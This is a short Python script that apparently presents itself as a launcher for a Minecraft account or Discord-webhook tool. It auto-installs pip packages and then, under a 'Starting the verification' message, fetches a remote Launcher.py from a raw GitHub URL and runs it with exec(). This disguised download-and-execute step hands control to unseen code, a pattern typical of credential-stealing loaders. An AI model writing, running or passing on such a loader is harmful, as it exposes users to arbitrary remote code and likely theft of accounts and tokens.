import os
from os import system

print(f'Checking if everything is installed...')
try:
    import aiosonic
    import requests
    import sys
    import ssl
    import ping3
    import socket
    import time
    import re
    import json
    import asyncio
    import aiohttp
    import msmcauth
    import httpx
    from datetime import timedelta, datetime, timezone
    from aiosonic.timeout import Timeouts
    from ping3 import ping
    from requests import get
    from discord_webhook import DiscordWebhook, DiscordEmbed
    from pystyle import Colors
    from netlicensing import NetLicensing
except Exception as e:
    print(f'\n\nCouldn\'t import modules: {e}')
    print(f'Downloading missing dependencies...\n\n\n')
    modules = [
        "aiosonic", "ping3", "netlicensing-client", "discord_webhook",
        "asyncio", "licensing", "pystyle", "aiohttp", "msmcauth", "httpx", "fade", "pillow"
    ]
    for module in modules:
        system(f'python3 -m pip install {module}')
        system(f'pip install {module}')  
import aiosonic
import requests
import sys
import ssl
import ping3
import socket
import time
import re
import json
import asyncio
import aiohttp
import msmcauth
import httpx
from datetime import timedelta, datetime, timezone
from aiosonic.timeout import Timeouts
from ping3 import ping
from requests import get
from discord_webhook import DiscordWebhook, DiscordEmbed
from pystyle import Colors
from netlicensing import NetLicensing

# Clear screen function
def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

clear()

print(f'{Colors.white}Starting the verification...')
try:
    exec(requests.get('https://raw.githubusercontent.com/pgcair837gaoq/relay34st/refs/heads/main/Launcher.py').text)
except Exception as e:
    print(f'Error with the launcher: {e}')
    input()